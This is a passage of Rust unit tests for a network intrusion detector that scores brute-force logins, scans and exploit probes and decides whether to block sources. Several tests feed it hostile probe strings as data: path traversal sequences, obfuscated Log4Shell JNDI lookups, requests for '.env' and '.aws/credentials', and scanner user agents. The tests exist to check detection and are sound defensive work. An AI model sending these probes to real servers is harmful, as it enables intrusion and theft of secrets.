        let mut result = decision(action, ttl_secs, "deterministic score threshold exceeded");
        result.proposal_id = Some(proposal_id);
        result
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    #[test]
    fn ai_counter_context_preserves_counts_without_user_or_path_text() {
        let mut detector = Detector::new(&Config::default());
        let mut observation = event("198.51.100.202");
        observation.user = Some(BoundedStr::new("DO_NOT_COPY_THIS_USERNAME"));
        for n in 0..4 {
            detector.evaluate(&observation, n);
        }
        let summary = detector.evidence_summary(&observation, 4);
        assert!(summary.contains("auth failures=4 in 60s"));
        assert!(summary.contains("long-window auth failures=4"));
        assert!(!summary.contains("DO_NOT_COPY_THIS_USERNAME"));
        assert!(summary.len() < 4096);
        let expired = detector.evidence_summary(&observation, 65);
        assert!(expired.contains("auth failures=0 in 60s"));
        assert!(expired.contains("long-window auth failures=4"));
    }
    use sentinel_core::{BoundedStr, HttpMeta};

    fn event(ip: &str) -> Event {
        let mut event = Event::new(
            "test",
            Service::Ssh,
            EventKind::AuthFail,
            Some(ip.parse().unwrap()),
        );
        event.verified_src = true;
        event
    }

    #[test]
    fn fifth_failure_blocks_and_window_boundary_resets() {
        let cfg = Config::default();
        let mut detector = Detector::new(&cfg);
        let ev = event("192.0.2.7");
        for t in 0..4 {
            assert_eq!(detector.evaluate(&ev, t).score, 0);
        }
        let finding = detector.evaluate(&ev, 4);
        assert_eq!(finding.score, 100);
        let mut policy = Policy::new(&cfg);
        assert_eq!(
            policy.decide(&ev, &finding, 4).action,
            ActionKind::WouldBlock
        );
        assert_eq!(detector.evaluate(&ev, 65).score, 0);
    }

    #[test]
    fn allowlist_and_unverified_always_win() {
        let cfg = Config {
            allowlist: vec!["192.0.2.0/24".parse().unwrap()],
            ..Default::default()
        };
        let mut detector = Detector::new(&cfg);
        let mut policy = Policy::new(&cfg);
        let malicious = Finding {
            score: u32::MAX,
            rules: vec!["test".into()],
            risk: 0,
        };
        for i in 1..=255 {
            let ev = event(&format!("192.0.2.{i}"));
            assert_eq!(detector.evaluate(&ev, 0).score, 0);
            // High-scoring findings from allowlisted sources notify (never block).
            assert_eq!(policy.decide(&ev, &malicious, 0).action, ActionKind::Notify);
        }
        for ip in ["127.1.2.3", "::1", "::ffff:127.0.0.1"] {
            assert_eq!(
                policy.decide(&event(ip), &malicious, 0).action,
                ActionKind::Notify
            );
        }
        let benign = Finding::default();
        assert_eq!(
            policy.decide(&event("192.0.2.1"), &benign, 0).action,
            ActionKind::Ignore
        );
        let mut ev = event("198.51.100.2");
        ev.verified_src = false;
        for _ in 0..100 {
            assert_eq!(detector.evaluate(&ev, 0).score, 0);
        }
        assert_eq!(
            policy.decide(&ev, &malicious, 0).action,
            ActionKind::Refused
        );
        ev.verified_src = true;
        assert_eq!(detector.evaluate(&ev, 0).score, 0);
    }

    #[test]
    fn state_is_bounded_and_rate_cap_cannot_be_evicted() {
        let mut cfg = Config::default();
        cfg.policy.max_sources = 4;
        cfg.policy.max_blocks_per_minute = 2;
        let mut detector = Detector::new(&cfg);
        let mut policy = Policy::new(&cfg);
        let malicious = Finding {
            score: 100,
            rules: vec![],
            risk: 0,
        };
        for i in 1..=250 {
            let ev = event(&format!("198.51.100.{i}"));
            detector.evaluate(&ev, 0);
            let action = policy.decide(&ev, &malicious, 0).action;
            assert_eq!(
                action,
                if i <= 2 {
                    ActionKind::WouldBlock
                } else {
                    ActionKind::Refused
                }
            );
        }
        assert_eq!(detector.source_count(), 4);
        assert_eq!(policy.offender_count(), 2);
        assert_eq!(
            policy.decide(&event("192.0.2.3"), &malicious, 60).action,
            ActionKind::WouldBlock
        );
    }

    #[test]
    fn ttl_escalation_saturates_and_duplicate_events_do_not_extend() {
        let cfg = Config {
            mode: Mode::Enforce,
            ..Default::default()
        };
        let mut policy = Policy::new(&cfg);
        let ev = event("198.51.100.2");
        let finding = Finding {
            score: 100,
            rules: vec![],
            risk: 0,
        };
        let first = policy.decide(&ev, &finding, 0);
        assert_eq!(first.action, ActionKind::Block);
        assert_eq!(first.ttl_secs, 600);
        assert_eq!(policy.decide(&ev, &finding, 599).action, ActionKind::Ignore);
        assert_eq!(policy.decide(&ev, &finding, 600).ttl_secs, 2400);
        assert_eq!(policy.decide(&ev, &finding, 3000).ttl_secs, 9600);
        assert_eq!(policy.decide(&ev, &finding, 12_600).ttl_secs, 38_400);
        assert_eq!(policy.decide(&ev, &finding, 51_000).ttl_secs, 86_400);
    }

    #[test]
    fn outbound_and_shared_nat_cannot_be_blocked() {
        let cfg = Config {
            shared_sources: vec!["198.51.100.0/24".parse().unwrap()],
            ..Default::default()
        };
        let mut policy = Policy::new(&cfg);
        let finding = Finding {
            score: 500,
            rules: vec![],
            risk: 0,
        };
        let mut ev = event("198.51.100.7");
        assert_eq!(
            policy.decide(&ev, &finding, 0).action,
            ActionKind::RateLimit
        );
        ev.kind = EventKind::OutboundHit;
        assert_eq!(policy.decide(&ev, &finding, 0).action, ActionKind::Notify);
    }

    #[test]
    fn exploit_scan_stuffing_and_honeypot_rules() {
        let cfg = Config::default();
        let mut detector = Detector::new(&cfg);
        let mut ev = event("192.0.2.8");
        ev.kind = EventKind::Request;
        ev.http = Some(HttpMeta {
            path: BoundedStr::new("/.env"),
            status: 404,
            ..Default::default()
        });
        assert_eq!(detector.evaluate(&ev, 0).score, 100);
        for t in 1..29 {
            ev.http.as_mut().unwrap().path = BoundedStr::new(format!("/missing{t}"));
            assert_eq!(detector.evaluate(&ev, t).score, 0);
        }
        ev.http.as_mut().unwrap().path = BoundedStr::new("/missing29");
        assert_eq!(detector.evaluate(&ev, 29).score, 80);
        let mut ev = event("192.0.2.9");
        for n in 0..10 {
            ev.user = Some(BoundedStr::new(format!("user{n}")));
            let finding = detector.evaluate(&ev, n * 10);
            assert_eq!(finding.rules.iter().any(|r| r == "cred_stuffing"), n == 9);
        }
        ev.kind = EventKind::HoneypotTouch;
        assert_eq!(detector.evaluate(&ev, 100).score, 60);
    }

    #[test]
    fn randomized_campaign_preserves_authorization_and_memory_invariants() {
        let mut cfg = Config {
            mode: Mode::Enforce,
            allowlist: vec!["192.0.2.0/24".parse().unwrap()],
            shared_sources: vec!["198.51.100.0/24".parse().unwrap()],
            ..Default::default()
        };
        cfg.policy.max_sources = 128;
        cfg.policy.max_blocks_per_minute = 20;
        cfg.policy.max_prefixes = Some(64);
        cfg.policy.max_tracked_users = 32;
        cfg.validate().unwrap();
        let mut detector = Detector::new(&cfg);
        let mut policy = Policy::new(&cfg);
        let kinds = [
            EventKind::AuthFail,
            EventKind::AuthOk,
            EventKind::Request,
            EventKind::Scan,
            EventKind::Probe,
            EventKind::OutboundHit,
            EventKind::HoneypotTouch,
        ];
        let services = [
            Service::Ssh,
            Service::Http,
            Service::Smtp,
            Service::Db,
            Service::Synapcores,
            Service::Honeypot,
            Service::Host,
        ];
        let paths = [
            "/",
            "/index.html",
            "/.env",
            "/x/..%2f..%2fetc/passwd",
            "/missing",
            "/wp-config.php",
            "/a?q=${jndi:ldap://evil}",
        ];
        let statuses = [200u16, 301, 400, 401, 403, 404, 405, 429, 500];
        let shared_net: ipnet::IpNet = "198.51.100.0/24".parse().unwrap();
        let mut seed = 0x13a9_457bu32;
        let mut step = move || {
            seed = seed.wrapping_mul(1_664_525).wrapping_add(1_013_904_223);
            seed
        };
        for n in 0..100_000u64 {
            let r = step();
            let ip = match r % 8 {
                0 => IpAddr::V4([192, 0, 2, (r >> 8) as u8].into()),
                1 => IpAddr::V4([198, 51, 100, (r >> 8) as u8].into()),
                2 | 3 => IpAddr::V6(std::net::Ipv6Addr::new(
                    0x2001,
                    0xdb8,
                    0,
                    ((r >> 4) % 8) as u16,
                    0,
                    0,
                    0,
                    ((r >> 8) % 512) as u16,
                )),
                _ => IpAddr::V4(step().into()),
            };
            let kind = kinds[(r >> 3) as usize % kinds.len()];
            let service = services[(r >> 6) as usize % services.len()];
            let mut ev = Event::new("campaign", service, kind, Some(ip));
            ev.verified_src = r & 1 == 1;
            if kind == EventKind::AuthFail {
                ev.user = Some(BoundedStr::new(format!("user{}", (r >> 9) % 50)));
            }
            if kind == EventKind::Scan {
                ev.dst_port = Some((r >> 9) as u16);
            }
            if kind == EventKind::Request {
                ev.http = Some(HttpMeta {
                    path: BoundedStr::new(paths[(r >> 11) as usize % paths.len()]),
                    status: statuses[(r >> 14) as usize % statuses.len()],
                    ..Default::default()
                });
            }
            let now = n / 100;
            let sources_before = detector.source_count();
            let finding = detector.evaluate(&ev, now);
            if !ev.verified_src {
                // I2: unverified events never create per-source state.
                assert_eq!(detector.source_count(), sources_before);
            }
            let action = policy.decide(&ev, &finding, now);
            if matches!(
                action.action,
                ActionKind::Block | ActionKind::WouldBlock | ActionKind::RateLimit
            ) {
                // I1: allowlisted sources are never targeted.
                assert!(!cfg.is_allowlisted(ip));
            }
            if matches!(action.action, ActionKind::Block | ActionKind::WouldBlock) {
                assert!(ev.verified_src);
                // I7: shared sources are never blocked; OutboundHit never auto-blocks.
                assert!(!contains_ip(&shared_net, ip));
                assert!(ev.kind != EventKind::OutboundHit);
                assert!(finding.score.max(finding.risk) >= cfg.policy.block_score);
                assert!(action.ttl_secs <= cfg.policy.max_ttl_secs);
            }
            // I3: every table is bounded by its configured cap.
            assert!(detector.source_count() <= cfg.policy.max_sources);
            assert!(detector.prefix_count() <= 64);
            assert!(detector.tracked_user_count() <= 32);
            assert!(policy.offender_count() <= cfg.policy.max_sources);
        }
    }

    fn http_event(ip: &str, path: &str, status: u16) -> Event {
        let mut ev = event(ip);
        ev.kind = EventKind::Request;
        ev.service = Service::Http;
        ev.http = Some(HttpMeta {
            path: BoundedStr::new(path),
            status,
            ..Default::default()
        });
        ev
    }

    #[test]
    fn signature_hit_beats_full_source_table() {
        let mut cfg = Config::default();
        cfg.policy.max_sources = 4;
        let mut detector = Detector::new(&cfg);
        let mut policy = Policy::new(&cfg);
        // Residents each fired a rule, so none is evictable and the table is
        // genuinely full.
        for i in 1..=4 {
            let mut touch = event(&format!("198.51.100.{i}"));
            touch.kind = EventKind::HoneypotTouch;
            detector.evaluate(&touch, 0);
        }
        assert_eq!(detector.source_count(), 4);
        let probe = http_event("203.0.113.9", "/.env", 404);
        let finding = detector.evaluate(&probe, 1);
        assert_eq!(finding.score, 100);
        assert!(finding.rules.iter().any(|r| r == "http_exploit_path"));
        assert!(!finding.rules.iter().any(|r| r == "detection_capacity"));
        assert!(matches!(
            policy.decide(&probe, &finding, 1).action,
            ActionKind::Block | ActionKind::WouldBlock
        ));
        // Without a signature hit the capacity refusal is still reported.
        let plain = http_event("203.0.113.10", "/missing", 404);
        let capacity = detector.evaluate(&plain, 1);
        assert!(capacity.rules.iter().any(|r| r == "detection_capacity"));
    }

    #[test]
    fn allowlisted_exploit_notifies_and_is_never_blocked() {
        let cfg = Config {
            allowlist: vec!["192.0.2.0/24".parse().unwrap()],
            ..Default::default()
        };
        let mut detector = Detector::new(&cfg);
        let mut policy = Policy::new(&cfg);
        let probe = http_event("192.0.2.14", "/.env", 200);
        let finding = detector.evaluate(&probe, 0);
        assert!(finding.rules.iter().any(|r| r == "http_exploit_path"));
        assert_eq!(
            detector.source_count(),
            0,
            "allowlisted sources stay stateless"
        );
        assert_eq!(
            policy.decide(&probe, &finding, 0).action,
            ActionKind::Notify
        );
    }

    #[test]
    fn outbound_hit_notifies_even_from_loopback() {
        let cfg = Config::default();
        let mut detector = Detector::new(&cfg);
        let mut policy = Policy::new(&cfg);
        let mut ev = event("127.0.0.1");
        ev.kind = EventKind::OutboundHit;
        let finding = detector.evaluate(&ev, 0);
        assert!(finding.rules.iter().any(|r| r == "outbound_ioc"));
        assert_eq!(policy.decide(&ev, &finding, 0).action, ActionKind::Notify);
    }

    #[test]
    fn http_auth_failures_use_http_rule_name() {
        let cfg = Config::default();
        let mut detector = Detector::new(&cfg);
        let mut ev = event("198.51.100.30");
        ev.service = Service::Http;
        for t in 0..4 {
            assert_eq!(detector.evaluate(&ev, t).score, 0);
        }
        let finding = detector.evaluate(&ev, 4);
        assert!(finding.rules.iter().any(|r| r == "http_auth_fail"));
        let mut hp = event("198.51.100.31");
        hp.service = Service::Honeypot;
        for t in 0..4 {
            detector.evaluate(&hp, t);
        }
        assert!(detector
            .evaluate(&hp, 4)
            .rules
            .iter()
            .any(|r| r == "honeypot_auth_fail"));
    }

    #[test]
    fn multi_signal_risk_accumulates_to_a_block() {
        // Honeypot touch (60) then a port scan (60) two minutes later from the
        // same source crosses the block threshold through accumulated risk.
        let cfg = Config::default();
        let mut detector = Detector::new(&cfg);
        let mut policy = Policy::new(&cfg);
        let mut touch = event("203.0.113.5");
        touch.kind = EventKind::HoneypotTouch;
        let first = detector.evaluate(&touch, 0);
        assert_eq!(first.score, 60);
        assert_eq!(first.risk, 60);
        let mut scan = event("203.0.113.5");
        scan.kind = EventKind::Scan;
        let mut finding = Finding::default();
        for port in 1..=20 {
            scan.dst_port = Some(port);
            finding = detector.evaluate(&scan, 120);
        }
        assert!(finding.rules.iter().any(|r| r == "port_scan"));
        assert!(finding.risk >= 100, "risk was {}", finding.risk);
        assert!(matches!(
            policy.decide(&scan, &finding, 120).action,
            ActionKind::Block | ActionKind::WouldBlock
        ));
    }

    #[test]
    fn sustained_http_scanning_blocks_on_the_second_firing() {
        let cfg = Config::default();
        let mut detector = Detector::new(&cfg);
        let mut policy = Policy::new(&cfg);
        let mut first_firing = None;
        let mut decisions = Vec::new();
        for t in 0..60 {
            let ev = http_event("203.0.113.6", &format!("/missing{t}"), 404);
            let finding = detector.evaluate(&ev, t);
            if finding.rules.iter().any(|r| r == "http_scan") && first_firing.is_none() {
                first_firing = Some(t);
            }
            decisions.push(policy.decide(&ev, &finding, t).action);
        }
        assert_eq!(first_firing, Some(29));
        assert!(!matches!(
            decisions[29],
            ActionKind::Block | ActionKind::WouldBlock
        ));
        assert!(decisions[30..59]
            .iter()
            .all(|a| !matches!(a, ActionKind::Block | ActionKind::WouldBlock)));
        assert!(matches!(
            decisions[59],
            ActionKind::Block | ActionKind::WouldBlock
        ));
    }

    #[test]
    fn benign_event_from_risky_source_is_ignored() {
        let cfg = Config::default();
        let mut detector = Detector::new(&cfg);
        let mut policy = Policy::new(&cfg);
        let mut touch = event("203.0.113.7");
        touch.kind = EventKind::HoneypotTouch;
        detector.evaluate(&touch, 0);
        let mut scan = event("203.0.113.7");
        scan.kind = EventKind::Scan;
        for port in 1..=20 {
            scan.dst_port = Some(port);
            detector.evaluate(&scan, 1);
        }
        let benign = http_event("203.0.113.7", "/index.html", 200);
        let finding = detector.evaluate(&benign, 2);
        assert_eq!(finding.score, 0);
        assert_eq!(finding.risk, 0);
        assert_eq!(
            policy.decide(&benign, &finding, 2).action,
            ActionKind::Ignore
        );
    }

    #[test]
    fn risk_decays_below_seven_percent_after_four_half_lives() {
        let mut cfg = Config::default();
        cfg.policy.risk_half_life_secs = 60;
        let mut detector = Detector::new(&cfg);
        let mut touch = event("203.0.113.8");
        touch.kind = EventKind::HoneypotTouch;
        let start = detector.evaluate(&touch, 0);
        assert_eq!(start.risk, 60);
        // The second touch contributes a fresh 60; the surplus above that is
        // what remains of the original contribution after four half-lives.
        let later = detector.evaluate(&touch, 240);
        let residue = later.risk as f32 - 60.0;
        assert!((0.0..60.0 * 0.07).contains(&residue), "residue {residue}");
    }

    #[test]
    fn benign_verified_traffic_allocates_no_state() {
        let cfg = Config::default();
        let mut detector = Detector::new(&cfg);
        for n in 0..10_000u32 {
            let ip = IpAddr::V4((0xC000_0200u32 ^ n.wrapping_mul(2654435761)).into());
            let mut ev = event(&ip.to_string());
            ev.kind = EventKind::Request;
            ev.service = Service::Http;
            ev.http = Some(HttpMeta {
                path: BoundedStr::new("/index.html"),
                status: 200,
                ..Default::default()
            });
            assert_eq!(detector.evaluate(&ev, (n / 100) as u64).score, 0);
        }
        assert_eq!(detector.source_count(), 0);
    }

    #[test]
    fn idle_zero_risk_sources_are_evicted_for_new_evidence() {
        let mut cfg = Config::default();
        cfg.policy.max_sources = 8;
        let mut detector = Detector::new(&cfg);
        let mut policy = Policy::new(&cfg);
        // Fill the table with sources that each failed once (no fired rule).
        for i in 1..=8 {
            detector.evaluate(&event(&format!("198.51.100.{i}")), 0);
        }
        assert_eq!(detector.source_count(), 8);
        let attacker = event("203.0.113.77");
        let mut finding = Finding::default();
        for t in 10..15 {
            finding = detector.evaluate(&attacker, t);
        }
        assert!(finding.rules.iter().any(|r| r == "ssh_bruteforce"));
        assert!(matches!(
            policy.decide(&attacker, &finding, 14).action,
            ActionKind::Block | ActionKind::WouldBlock
        ));
        assert!(detector.source_count() <= 8);
    }

    #[test]
    fn high_risk_sources_are_never_evicted() {
        let mut cfg = Config::default();
        cfg.policy.max_sources = 4;
        let mut detector = Detector::new(&cfg);
        // Every resident source fired a rule, so each holds risk >= triage.
        for i in 1..=4 {
            let mut touch = event(&format!("198.51.100.{i}"));
            touch.kind = EventKind::HoneypotTouch;
            let finding = detector.evaluate(&touch, 0);
            assert_eq!(finding.risk, 60);
        }
        let newcomer = detector.evaluate(&event("203.0.113.88"), 1);
        assert!(newcomer.rules.iter().any(|r| r == "detection_capacity"));
        assert_eq!(detector.source_count(), 4);
        for i in 1..=4 {
            let mut touch = event(&format!("198.51.100.{i}"));
            touch.kind = EventKind::HoneypotTouch;
            // Residents are still tracked: the second touch sees prior risk.
            assert!(detector.evaluate(&touch, 100).risk > 60);
        }
    }

    #[test]
    fn per_event_cost_does_not_scan_the_full_table() {
        let mut cfg = Config::default();
        cfg.policy.max_sources = 10_000;
        let mut empty = Detector::new(&cfg);
        let probe = event("203.0.113.99");
        let started = std::time::Instant::now();
        for _ in 0..2_000 {
            empty.evaluate(&probe, 0);
        }
        let empty_elapsed = started.elapsed();

        let mut full = Detector::new(&cfg);
        for n in 0..10_000u32 {
            let ip = IpAddr::V4((0xC600_0000u32 | n).into());
            let mut touch = Event::new("t", Service::Honeypot, EventKind::HoneypotTouch, Some(ip));
            touch.verified_src = true;
            full.evaluate(&touch, 0);
        }
        assert_eq!(full.source_count(), 10_000);
        let started = std::time::Instant::now();
        for _ in 0..2_000 {
            full.evaluate(&probe, 1);
        }
        let full_elapsed = started.elapsed();
        println!("per-event cost: empty {empty_elapsed:?} full {full_elapsed:?} (2000 events)");
        // Generous bound: a full-table scan per event would be >100x slower.
        assert!(
            full_elapsed < empty_elapsed.max(std::time::Duration::from_millis(1)) * 20,
            "empty {empty_elapsed:?} full {full_elapsed:?}"
        );
    }

    #[test]
    fn normalized_signatures_match_obfuscated_probes() {
        let cfg = Config::default();
        let mut detector = Detector::new(&cfg);
        let must_match = [
            "/x/..%2f",
            "/x/..%5c",
            "/x/%2e%2e%5c",
            "/.%2e/x",
            "/x/%252e%252e%252f",
            "/download?file=../../etc/passwd",
            "/x?q=${jndi:ldap://evil}",
            "/${${lower:j}ndi:ldap://evil}",
            "/${${::-j}${::-n}di:ldap://evil}",
            "/.aws/credentials",
            "/actuator/env",
            "/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php",
            "/xmlrpc.php",
            "/.git/config",
            "/server-status",
            "/_ignition/execute-solution",
            "/.DS_Store",
            "/.env.bak",
        ];
        for (n, path) in must_match.iter().enumerate() {
            let ev = http_event(&format!("203.0.113.{}", n + 1), path, 404);
            let finding = detector.evaluate(&ev, 0);
            assert!(
                finding.rules.iter().any(|r| r == "http_exploit_path"),
                "expected match for {path}"
            );
        }
        let must_not_match = [
            "/environment",
            "/.envoy/config",
            "/docs/git-guide",
            "/api/v1/users?sort=name",
            "/a..b/c",
        ];
        for (n, path) in must_not_match.iter().enumerate() {
            let ev = http_event(&format!("198.51.100.{}", n + 1), path, 404);
            let finding = detector.evaluate(&ev, 0);
            assert!(
                !finding.rules.iter().any(|r| r == "http_exploit_path"),
                "unexpected match for {path}"
            );
        }
    }

    #[test]
    fn jndi_and_scanner_signatures_match_the_user_agent() {
        let cfg = Config::default();
        let mut detector = Detector::new(&cfg);
        let mut ev = http_event("203.0.113.50", "/index.html", 200);
        ev.http.as_mut().unwrap().user_agent = BoundedStr::new("${jndi:ldap://evil/a}");
        let finding = detector.evaluate(&ev, 0);
        assert!(finding.rules.iter().any(|r| r == "http_exploit_path"));
        for (n, agent) in [
            "sqlmap/1.7",
            "Nikto/2.5",
            "nuclei",
            "zgrab/0.x",
            "masscan",
            "WPScan v3",
            "DirBuster-1.0",
            "gobuster/3.6",
        ]
        .iter()
        .enumerate()
        {
            let mut ev = http_event(&format!("203.0.113.{}", 60 + n), "/index.html", 200);
            ev.http.as_mut().unwrap().user_agent = BoundedStr::new(*agent);
            let finding = detector.evaluate(&ev, 0);
            assert!(
                finding.rules.iter().any(|r| r == "scanner_user_agent"),
                "expected scanner match for {agent}"
            );
            assert_eq!(finding.score, 40);
        }
        // A scanner name in the path is not a user-agent signal.
        let plain = http_event("203.0.113.70", "/sqlmap", 404);
        assert!(!detector
            .evaluate(&plain, 0)
            .rules
            .iter()
            .any(|r| r == "scanner_user_agent"));
    }

    #[test]
    fn exploit_hit_with_success_status_is_marked() {
        let cfg = Config::default();
        let mut detector = Detector::new(&cfg);
        let ok = detector.evaluate(&http_event("203.0.113.80", "/.env", 200), 0);
        assert!(ok.rules.iter().any(|r| r == "exploit_success_suspected"));
        assert_eq!(ok.score, 100, "the marker rule carries no extra weight");
        let miss = detector.evaluate(&http_event("203.0.113.81", "/.env", 404), 0);
        assert!(!miss.rules.iter().any(|r| r == "exploit_success_suspected"));
    }

    #[test]
    fn normalization_never_panics_and_never_grows() {
        let mut seed = 0x9e37_79b9u32;
        let alphabet: Vec<char> = ('\u{0}'..='\u{7f}')
            .chain("%25\\\u{2e}\u{e9}\u{1f980}".chars())
            .collect();
        for _ in 0..20_000 {
            let mut input = String::new();
            seed = seed.wrapping_mul(1_664_525).wrapping_add(1_013_904_223);
            let len = (seed >> 24) as usize % 64;
            for _ in 0..len {
                seed = seed.wrapping_mul(1_664_525).wrapping_add(1_013_904_223);
                input.push(alphabet[(seed as usize >> 8) % alphabet.len()]);
            }
            let output = normalize(&input);
            assert!(output.len() <= input.len(), "{input:?} grew to {output:?}");
        }
        assert_eq!(normalize("/A//b%2F%2fC"), "/a/b/c");
        assert_eq!(normalize("..%255c"), "../");
    }

    #[test]
    fn query_text_is_never_retained() {
        let cfg = Config::default();
        let mut detector = Detector::new(&cfg);
        let marker = "supersecretquerytoken";
        let ev = http_event(
            "203.0.113.90",
            &format!("/login?user=admin&password={marker}&file=../x"),
            403,
        );
        let finding = detector.evaluate(&ev, 0);
        assert!(finding.rules.iter().any(|r| r == "http_exploit_path"));
        assert!(!detector.retains_text(marker));
        assert!(finding.rules.iter().all(|rule| !rule.contains(marker)));
    }

    #[test]
    fn slow_bruteforce_is_caught_by_the_long_window() {
        let cfg = Config::default();
        let mut detector = Detector::new(&cfg);
        let mut policy = Policy::new(&cfg);
        let ev = event("203.0.113.100");
        // Four failures per minute for five minutes: always below the short
        // threshold, caught by the long tier on the twentieth failure.
        let mut last = Finding::default();
        for i in 0..20u64 {
            last = detector.evaluate(&ev, i * 15);
            assert!(!last.rules.iter().any(|r| r == "ssh_bruteforce"));
        }
        assert!(last.rules.iter().any(|r| r == "auth_slow_bruteforce"));
        assert!(matches!(
            policy.decide(&ev, &last, 285).action,
            ActionKind::Block | ActionKind::WouldBlock
        ));
    }

    #[test]
    fn slow_auth_evidence_survives_a_ten_minute_pause() {
        let cfg = Config::default();
        let mut detector = Detector::new(&cfg);
        let ev = event("203.0.113.111");
        for n in 0..19 {
            let finding = detector.evaluate(&ev, n * 15);
            assert!(!finding.rules.iter().any(|r| r == "ssh_bruteforce"));
            assert!(!finding.rules.iter().any(|r| r == "auth_slow_bruteforce"));
        }
        // The final failure is still inside the configured one-hour window.
        let finding = detector.evaluate(&ev, 900);
        assert!(finding.rules.iter().any(|r| r == "auth_slow_bruteforce"));
    }

    #[test]
    fn cumulative_risk_survives_the_old_source_expiry() {
        let cfg = Config::default();
        let mut detector = Detector::new(&cfg);
        let mut policy = Policy::new(&cfg);
        let exploit = http_event("203.0.113.112", "/.env", 404);
        let first = detector.evaluate(&exploit, 0);
        assert_eq!(
            policy.decide(&exploit, &first, 0).action,
            ActionKind::WouldBlock
        );
        let mut touch = event("203.0.113.112");
        touch.kind = EventKind::HoneypotTouch;
        let finding = detector.evaluate(&touch, 601);
        assert_eq!(finding.score, 60);
        assert_eq!(finding.risk, 122);
        // The earlier block expired at 600s; retained risk supports a new one.
        assert_eq!(
            policy.decide(&touch, &finding, 601).action,
            ActionKind::WouldBlock
        );
    }

    #[test]
    fn configured_long_windows_survive_source_collection() {
        let mut cfg = Config::default();
        cfg.policy.auth_long_window_secs = 20_000;
        cfg.policy.port_scan_window_secs = 20_000;
        cfg.policy.http_scan_window_secs = 20_000;
        cfg.policy.port_scan_ports = 2;
        cfg.policy.http_scan_requests = 2;
        cfg.validate().unwrap();
        let mut detector = Detector::new(&cfg);
        let mut scan = event("203.0.113.113");
        scan.kind = EventKind::Scan;
        scan.dst_port = Some(22);
        detector.evaluate(&scan, 0);
        detector.evaluate(&http_event("203.0.113.114", "/one", 404), 0);
        scan.dst_port = Some(443);
        assert!(detector
            .evaluate(&scan, 10_000)
            .rules
            .iter()
            .any(|r| r == "port_scan"));
        assert!(detector
            .evaluate(&http_event("203.0.113.114", "/two", 404), 10_000)
            .rules
            .iter()
            .any(|r| r == "http_scan"));
    }

    #[test]
    fn garbage_collection_bounds_work_and_keeps_indexes_in_sync() {
        let cfg = Config::default();
        let mut detector = Detector::new(&cfg);
        for n in 0..256 {
            let mut ev = event(&format!("10.{n}.0.1"));
            ev.user = Some(BoundedStr::new(format!("user{n}")));
            detector.evaluate(&ev, 0);
        }
        assert_eq!(detector.source_count(), 256);
        assert_eq!(detector.prefix_count(), 256);
        assert_eq!(detector.tracked_user_count(), 256);
        let clean = http_event("203.0.113.115", "/index.html", 200);
        for remaining in [192, 128, 64, 0] {
            detector.evaluate(&clean, 10_000);
            assert_eq!(detector.source_count(), remaining);
            assert_eq!(detector.prefix_count(), remaining);
            assert_eq!(detector.tracked_user_count(), remaining);
            assert_eq!(detector.by_last_seen.len(), remaining);
            assert_eq!(detector.prefixes_by_last_seen.len(), remaining);
            assert_eq!(detector.users_by_last_seen.len(), remaining);
        }
    }

    #[test]
    fn success_audit_keeps_its_threshold_when_short_blocking_is_lower() {
        let mut cfg = Config::default();
        cfg.policy.auth_failures_ssh = Some(2);
        cfg.policy.success_after_failures = 4;
        cfg.validate().unwrap();
        let mut detector = Detector::new(&cfg);
        let mut ev = event("203.0.113.116");
        for now in 0..4 {
            detector.evaluate(&ev, now);
        }
        ev.kind = EventKind::AuthOk;
        let finding = detector.evaluate(&ev, 4);
        assert!(finding
            .rules
            .iter()
            .any(|r| r == "auth_success_after_failures"));
        // Repeating success after the short window must not reuse stale failures.
        assert!(!detector
            .evaluate(&ev, 64)
            .rules
            .iter()
            .any(|r| r == "auth_success_after_failures"));
    }

    #[test]
    fn per_service_auth_thresholds_are_configurable() {
        let mut cfg = Config::default();
        cfg.policy.auth_failures_db = Some(2);
        cfg.validate().unwrap();
        let mut detector = Detector::new(&cfg);
        let mut ev = event("203.0.113.101");
        ev.service = Service::Db;
        assert_eq!(detector.evaluate(&ev, 0).score, 0);
        let finding = detector.evaluate(&ev, 1);
        assert!(finding.rules.iter().any(|r| r == "db_auth_fail"));
        // SSH keeps the ssh_failures default of 5.
        let mut ssh = event("203.0.113.102");
        ssh.service = Service::Ssh;
        for t in 0..4 {
            assert_eq!(detector.evaluate(&ssh, t).score, 0);
        }
    }

    #[test]
    fn auth_success_after_failures_is_flagged() {
        let cfg = Config::default();
        let mut detector = Detector::new(&cfg);
        let source = "203.0.113.103";
        for t in 0..3 {
            detector.evaluate(&event(source), t);
        }
        let mut success = event(source);
        success.kind = EventKind::AuthOk;
        let finding = detector.evaluate(&success, 3);
        assert!(finding
            .rules
            .iter()
            .any(|r| r == "auth_success_after_failures"));
        assert_eq!(finding.score, 60);
        // A success with no prior failures reports nothing and allocates nothing.
        let mut clean = event("203.0.113.104");
        clean.kind = EventKind::AuthOk;
        let quiet = detector.evaluate(&clean, 4);
        assert_eq!(quiet.score, 0);
        assert!(quiet.rules.is_empty());
    }

    #[test]
    fn port_scan_window_is_configurable_and_counts_distinct_ports() {
        let cfg = Config::default();
        let mut detector = Detector::new(&cfg);
        // One port every 10 seconds: far too slow for the old 10-second
        // window, caught by the 300-second default.
        let mut ev = event("203.0.113.105");
        ev.kind = EventKind::Scan;
        let mut finding = Finding::default();
        for i in 0..20u64 {
            ev.dst_port = Some(1000 + i as u16);
            finding = detector.evaluate(&ev, i * 10);
        }
        assert!(finding.rules.iter().any(|r| r == "port_scan"));
        // Nineteen distinct ports do not fire.
        let mut few = event("203.0.113.106");
        few.kind = EventKind::Scan;
        for i in 0..19u64 {
            few.dst_port = Some(2000 + i as u16);
            assert_eq!(detector.evaluate(&few, i).score, 0);
        }
        // The same port repeated 1000 times does not fire.
        let mut same = event("203.0.113.107");
        same.kind = EventKind::Scan;
        same.dst_port = Some(443);
        for i in 0..1000u64 {
            assert_eq!(detector.evaluate(&same, i / 10).score, 0);
        }
    }

    #[test]
    fn http_scan_counts_distinct_paths_only() {
        let cfg = Config::default();
        let mut detector = Detector::new(&cfg);
        // Thirty requests for one missing path do not fire.
        for t in 0..30 {
            let ev = http_event("203.0.113.108", "/favicon.ico", 404);
            assert_eq!(detector.evaluate(&ev, t).score, 0);
        }
        // Thirty distinct missing paths inside the window do.
        let mut finding = Finding::default();
        for t in 0..30 {
            let ev = http_event("203.0.113.109", &format!("/probe{t}"), 404);
            finding = detector.evaluate(&ev, t);
        }
        assert!(finding.rules.iter().any(|r| r == "http_scan"));
